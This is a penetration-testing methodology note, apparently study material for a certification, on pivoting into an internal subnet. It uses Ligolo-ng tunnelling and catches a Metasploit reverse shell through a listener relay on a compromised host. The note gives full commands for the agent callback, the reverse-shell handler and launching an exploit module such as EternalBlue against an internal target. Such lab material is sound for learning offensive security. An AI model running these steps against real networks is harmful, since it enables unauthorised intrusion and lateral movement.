---
module: Pivoting And Tunneling
category: methodology
os: [linux, windows]
tags:
  - cpts
  - pivoting
  - tunneling
  - ligolo-ng
  - metasploit
  - reverse-shell
  - routing
---

# Ligolo-ng + Metasploit Internal Pivot Guide

Step-by-step workflow for routing traffic into an internal subnet with [[Ligolo-ng]] and catching a reverse shell in Metasploit through a Ligolo listener relay. See also [[TUN Interfaces]] for how the virtual interface carries routed traffic.

> [!TIP] Prerequisites
> - **Attack Box:** Your main machine running Metasploit and the Ligolo-ng Proxy.
> - **Jump/Foothold Host:** The compromised machine already on the internal network.
> - **Target:** The internal machine you want to exploit (`<TARGET_IP>`).
> - **Internal Subnet:** The CIDR range of the internal network (e.g., `10.0.0.0/24`).

---

## 1. Establish the Ligolo-ng Tunnel and Route

**Goal:** Make your Attack Box appear as if it is on the internal network by routing traffic through the compromised Jump Host.

### 1.1 Start the Ligolo-ng Proxy

Run the proxy binary on your Attack Box. You can specify a port (default is 11601) and an interface if needed.

```bash
sudo ./proxy -selfcert
```

### 1.2 Connect the Ligolo-ng Agent

On the **Jump/Foothold Host**, run the agent binary pointing it to your Attack Box’s IP address and the proxy port.

```bash
./agent -connect <ATTACK_BOX_IP>:11601 -ignore-cert
```

### 1.3 Select Session and Start Tunnel

Back in the **Ligolo-ng Proxy console** on your Attack Box:

List available sessions (if not auto-selected):

```bash
session
```

Select the agent session (replace `<SESSION_ID>` with the actual ID, usually `0` or `1`):

```bash
session -i <SESSION_ID>
```

Start the tunnel interface:

```bash
tunnel_start
```

### 1.4 Add Route on Attack Box

Add a route on your Attack Box to send all traffic for the internal subnet through the Ligolo [[TUN Interfaces|TUN interface]] (`ligolo`).

```bash
sudo ip route add <INTERNAL_SUBNET_CIDR> dev ligolo
```

*(Replace `<INTERNAL_SUBNET_CIDR>` with your target’s subnet, e.g., `172.16.1.0/24`)*

### Verification

- Run `ip route` on your Attack Box to confirm the route points to `ligolo`.
- Test connectivity to the Target’s critical port (e.g., SMB/445):

```bash
nc -zv <TARGET_IP> 445
```

---

## 2. Configure the Ligolo-ng Listener

**Goal:** Create a tunnel in Ligolo-ng that forwards incoming connections from the internal network back to your local Metasploit handler.

In the **Ligolo-ng Proxy console**, run the following command:

```bash
listener_add --addr <JUMP_HOST_INTERNAL_IP>:<LISTENER_PORT> --to 127.0.0.1:<MSF_HANDLER_PORT> --tcp
```

| Variable                  | Description                                       | Example       |
| :------------------------ | :------------------------------------------------ | :------------ |
| `<JUMP_HOST_INTERNAL_IP>` | Internal IP of the compromised host               | `10.10.10.10` |
| `<LISTENER_PORT>`         | A high-numbered port open on the Jump Host        | `30005`       |
| `<MSF_HANDLER_PORT>`      | Port your local Metasploit handler will listen on | `1337`        |

### Verification

- Run `listener_list` in Ligolo-ng. Confirm the listener is **Online** and mapped correctly.

---

## 3. Start the Local Metasploit Handler

**Goal:** Prepare Metasploit to receive the reverse shell on the local redirect port.

1. Open `msfconsole`.
2. Configure the handler:

```bash
use exploit/multi/handler
set PAYLOAD <YOUR_PAYLOAD_TYPE>      # e.g., windows/powershell_reverse_tcp
set LHOST 127.0.0.1                  # Listen locally
set LPORT <MSF_HANDLER_PORT>         # Must match the --to port from Step 2
set ExitOnSession false              # Keep handler alive after session
exploit -j                           # Run as background job
```

### Verification

- Run `jobs -l` in Metasploit. Confirm the handler is active on `tcp://127.0.0.1:<MSF_HANDLER_PORT>`.

---

## 4. Configure and Run the Exploit Module

**Goal:** Launch the exploit against the Target, pointing it to the Ligolo listener on the Jump Host.

Select the appropriate exploit module (e.g., MS17-010, EternalBlue, etc.):

```bash
use exploit/<EXPLOIT_MODULE_NAME>
```

Set the parameters:

```bash
set RHOSTS <TARGET_IP>               # The internal target IP
set PAYLOAD <YOUR_PAYLOAD_TYPE>      # Same as used in Step 3
set LHOST <JUMP_HOST_INTERNAL_IP>    # The internal IP of the Jump Host
set LPORT <LISTENER_PORT>            # The port Ligolo is listening on (from Step 2)
set DisablePayloadHandler true       # Prevents conflict with the global handler
```

Execute the exploit:

```bash
run
```

### Verification

- Run `sessions -l` in Metasploit. Confirm a new session has opened and remains active.

---

## Flow Diagram

```mermaid
flowchart LR
    subgraph External["Attack Box (External)"]
        direction TB
        TUN["ligolo TUN Interface<br/>(Route: INTERNAL_SUBNET_CIDR)"]
        MSF["Metasploit Handler<br/>(127.0.0.1:MSF_HANDLER_PORT)"]
        PROXY["Ligolo Proxy (:11601)"]
    end

    subgraph Internal["Internal Network"]
        direction LR
        JH["Jump / Foothold Host<br/>Ligolo Agent + Listener<br/>(JUMP_HOST_INTERNAL_IP:LISTENER_PORT)"]
        TGT["Target Machine<br/>(TARGET_IP)"]
    end

    %% Outbound path
    TUN -->|"1. Outbound exploit / probe<br/>via Ligolo tunnel"| JH
    JH -->|"1b. Forwarded into subnet<br/>(e.g., SMB :445)"| TGT

    %% Reverse shell path (Target -> Foothold -> Attack Box Handler)
    TGT -->|"2. Reverse shell connects to<br/>Foothold listener"| JH
    JH -->|"3. Relayed over Ligolo tunnel<br/>to local handler"| MSF

    PROXY --- TUN
    PROXY --- MSF
```

---

## Cleanup

Remove the Ligolo listener and stop the tunnel in the **Ligolo-ng Proxy console**:

```bash
listener_list
listener_stop <ID>
tunnel_stop
```

Remove the route from the Attack Box:

```bash
sudo ip route del <INTERNAL_SUBNET_CIDR> dev ligolo
```

Stop Metasploit jobs and sessions as needed:

```text
jobs -l
jobs -k <JOB_ID>
sessions -l
sessions -K
```
